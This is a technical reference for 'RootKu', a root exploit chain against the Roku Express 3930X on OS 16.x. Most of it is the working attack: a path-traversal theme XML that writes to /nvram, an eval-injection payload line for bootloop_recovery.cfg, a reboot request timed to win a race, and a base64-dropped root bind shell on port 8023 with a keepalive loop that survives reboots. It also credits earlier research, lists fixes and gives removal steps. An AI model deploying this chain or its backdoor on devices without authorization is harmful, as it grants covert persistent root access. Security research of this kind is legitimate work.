# RootKu — technical reference

All facts below were measured on a Roku Express **3930X** (Realtek "Lion Skin
1GB") running OS **16.0.4.853** (`AEH.04E00853A`) and **16.1.4** (`AEH.14E01227A`
and later `AEH.14E01234A`), unless marked as inherited from the original
RootKu research (Roku Streaming Stick+ 3830S2, 16.0.4.853).

## Preconditions

- Channel sideloading requires **developer mode ON** (`<developer-enabled>true</developer-enabled>`
  in `:8060/query/device-info`, dev installer on `:80`).
- Developer installer password (Digest realm `rokudev`).
- No token / app signature needed for sideload: plain zips install with
  `dev_key:false`.

## Primitive 1 — theme bitmap path traversal write

A channel's `manifest` may carry `theme=pkg:/theme.xml`:

```xml
<bitmap name="../../../../../../nvram/././././././././bootloop_recovery.cfg">
  <hdurl>pkg:/assets/second</hdurl>
</bitmap>
```

- `hdurl` selects the **source bytes** from the package; `name` becomes the
  **destination path under the native theme cache**.
- Six `../` climb out of the cache to `/`; redundant `./` segments leave the
  resolved path unchanged and avoid a theme-cache reuse/short-circuit behaviour.
- The destination is copied without a containment check. The write is limited
  only by filesystem permissions: `/tmp` and `/nvram` are writable; the system
  partition is read-only.
- Constraints observed:
  - `hdurl` must be a `pkg:/...` URI. A plain `http://` URL is silently ignored.
  - The target path needs the package's `source/` + `components/` present
    (Channel zip rules), otherwise the install fails first.
  - The write lands exact bytes: before installation the target file/dir did
    not exist; immediately after install `bootloop_recovery.cfg` matched the
    package asset byte-for-byte.

Chosen target: `/nvram/bootloop_recovery.cfg` — persistent across reboots and
read by a root-owned boot script.

## Primitive 2 — root `eval` at boot

`/bin/safe_mode_util.sh` (byte-identical on 16.0.4 and 16.1.4) parses
`/nvram/bootloop_recovery.cfg` with:

```sh
params() {
  ...
  while [ "$1" != "" ]; do
    local val=$(sed -n "s/^$1=//p" $CONFIG_FILE)
    if [ "$val" = "" ]; then
      ret=1
    fi
    eval "$1=$val"
    ...
```

Call path at boot: `/etc/autostart` → `/bin/launch_app.sh` →
`source safe_mode_util.sh` → `should_launch_rescueui` →
`extract_valid_config_file` → `params -e BootLoopCount RescueUI_BootLoopThreshold RescueUI_RecoveryEnabled WDBootCount`.

`params` runs as **uid 0** (verified: a test `id` redirected into
`/nvram/RootKu_POC` recorded `uid=0(root) gid=0(root)`). After `eval`, the
caller validates the four values with `case`:

- `BootLoopCount` and `RescueUI_BootLoopThreshold` must be digits only;
- `RescueUI_RecoveryEnabled` must be `true` or `false`.

The payload shape keeps those checks passing because the command substitution
outputs nothing:

```
BootLoopCount=0$( <commands> )
RescueUI_BootLoopThreshold=0
RescueUI_RecoveryEnabled=false
WDBootCount=0
```

## The rewrite race

`libUILib` (log tags `rec.cfg.set`, `rec.cfg.rename`) rebuilds
`/nvram/bootloop_recovery.cfg` to its defaults a short time after the theme
copy — observed at roughly **25 s** and **40 s** after launch. The writer
removes a pre-created `.tmp` file and renames a new temporary file over the
target, so pre-creating files does not stop it.

The chain therefore reboots **inside the window**:

```
POST :80/plugin_swup   mysubmit=Reboot   (Digest rokudev:<pw>)
```

The malformed Home icon (`HomeUIcrash.bmp`) in the package is **not required**
for this chain: it is only the channel icon used to make the manifest valid.
The reboot path used here is the `/plugin_swup Reboot` POST above, not the
Home UI icon crash that the original RootKu research used.

`rootku.py` waits `--delay 4` s after confirming `active-app == RootKu`
(i.e. after the channel launch has applied the theme), then posts the reboot.
The boot-time `eval` then runs the payload before the writer can replace it
again. Early/late reboots are the usual failure mode: re-run the chain (bump
`build_version=` in the manifest so the installer does not short-circuit
"Identical to previous version").

## Payload and root shell

`/nvram` is mounted `nosuid,nodev,noexec`; `/tmp` is a tmpfs with exec. The
payload lives in the cfg as one line; it base64-decodes a freestanding static
ARM binary into `/tmp` and starts it:

```
BootLoopCount=0$(echo <B64 of rs>|base64 -d >/tmp/rs;chmod 755 /tmp/rs;
/tmp/rs >/dev/null 2>&1 & cp /nvram/bootloop_recovery.cfg /tmp/rc.bak;
(while true; do cmp -s /tmp/rc.bak /nvram/bootloop_recovery.cfg ||
cp /tmp/rc.bak /nvram/bootloop_recovery.cfg; sleep 10; done) >/dev/null 2>&1 &)
```

Roku's busybox 1.22.1 rejects the applets `telnet telnetd tftp wget vi` with
`not authorized` even when run as uid 0 (restricted-applet table; the same
busybox binary md5 `a92d601fc92dfcc82c4616b7ddd4fe11` is in 16.0.4 and 16.1.4),
so the payload avoids them. `base64 chmod cmp cp sleep` are allowed.

`rs` (`src/rs.c`, 1,172 bytes, `-nostdlib -static`, raw EABI syscalls):

- `socket` + `bind` `0.0.0.0:8023` + `listen` + `accept4`;
- per connection `fork` → `dup2` stdio → `execve("/bin/sh", ["sh","-i"])`;
- parent reaps with `wait4(..., WNOHANG)`;
- writes `/nvram/RootKu_POC` (`root`) on start as execution proof.

## Persistence across reboots

The payload line itself installs the keepalive loop (shown above): it
snapshots the still-valid cfg into `/tmp/rc.bak` and restores it every 10 s
with `cmp`/`cp` whenever the OS writer reverts it. So on every boot:

1. `safe_mode_util.sh` evals the restored payload as uid 0 → `/tmp/rs` starts
   → `:8023` root shell is up (~20 s after reboot, no channel install/launch needed);
2. the keepalive loop keeps the cfg payload-shaped after the OS writer runs.

Verified with `POST /plugin_swup Reboot` (no channel launch) — `:8023` open
~20 s after the boot, shell `uid=0`, `ps` shows `rs` + the keepalive `sh` +
`sleep`.

OTA note: `/nvram` survives an update (the 16.0.4 → 16.1.4 update kept dev
mode and user settings), but the next build update (`AEH.14E01227A` →
`AEH.14E01234A`, `software-version` still 16.1.4) came back with
`developer-enabled=false`, `:80` closed and `:8023` gone. Treat OTA survival
as unconfirmed: after any update re-enable developer mode (physical remote
combo `Home Home Home Up Up Right Left Right Left Right`; ECP keypresses do not
open Developer Settings) and re-run the chain.

Remove the backdoor: overwrite `/nvram/bootloop_recovery.cfg` with the four
defaults (`BootLoopCount=1`, `RescueUI_BootLoopThreshold=6`,
`RescueUI_RecoveryEnabled=true`, `WDBootCount=0`) and kill the `rs` and
keepalive `sh`/`sleep` processes.

## Tested builds and results

| build | dev mode | theme write | chain result |
|---|---|---|---|
| 16.0.4.853 `AEH.04E00853A` | on | confirmed | theme write lands; earlier busybox-`telnetd` payloads died on the applet gate |
| 16.1.4 `AEH.14E01227A` | on | confirmed | full chain: install → launch → swup Reboot → root shell `:8023` (uid 0) + keepalive verified after reboot |
| 16.1.4 `AEH.14E01234A` | off (post-OTA) | n/a | `developer-enabled=false`, `:80`/`:8023` closed; re-enable dev mode then re-run |

## Limitations and suggested fixes

- The chain needs developer mode (channel sideload) and a dev-installer
  password; a device with dev mode off has no remote install path on this
  build.
- The theme write needs a reboot inside the ~25–60 s rewrite window; the
  keepalive only helps after the first successful boot.
- The system partition is read-only; writes are limited to writable mounts (`/nvram`, `/tmp`).
- Fixes that break the chain: canonicalize the theme bitmap destination inside
  the cache (reject `..`), and parse `bootloop_recovery.cfg` as data instead of
  passing values through `eval` in `safe_mode_util.sh`.

## Credits

- **Original RootKu exploit and proof of concept — Garbagebuild**:
  "RootKu: how I got root on Roku OS 16", <https://garbagebuild.github.io/rootku.html>
  (GitHub [@Garbagebuild](https://github.com/Garbagebuild)), tested on a Roku
  Streaming Stick+ 3830S2, OS 16.0.4.853. The theme bitmap path-traversal write,
  the `eval` in `safe_mode_util.sh`, the config-rewrite race window, the
  malformed BMP Home-icon reboot, the package self-removal and the :8023 shell
  server are all from that work. The self-contained channel package is at
  <https://garbagebuild.github.io/rootku_full_channel_poc.zip>.
- **RootMyRoku** (llamasoft) — <https://github.com/llamasoft/RootMyRoku>:
  earlier persistent root on Roku OS 9.4 with a Realtek Wi-Fi chip; origin of
  the port-8023 root telnet convention cited by RootKu.
- **Ammar Askar** — "Hacking a Roku TV to Control Lights",
  <https://blog.ammaraskar.com/roku-tv-philips-hues/>: earlier Roku file-read
  path traversal via URL handling.
- **Exploitee.rs / GTVHacker** and the Internet Archive Roku OS 9.4 disk image
  (<https://archive.org/details/roku_disk_image>): static-analysis source for
  the chain.
- **ECP2** (st4rburn) — <https://github.com/st4rburn/ECP2>.

This repo's additions: port/validation on the Roku Express 3930X (16.0.4.853
and 16.1.4 `AEH.14E01227A`), the `rs` freestanding shell server, the cfg
keepalive for reboot-safe persistence, and the `rootku.py` one-shot driver.
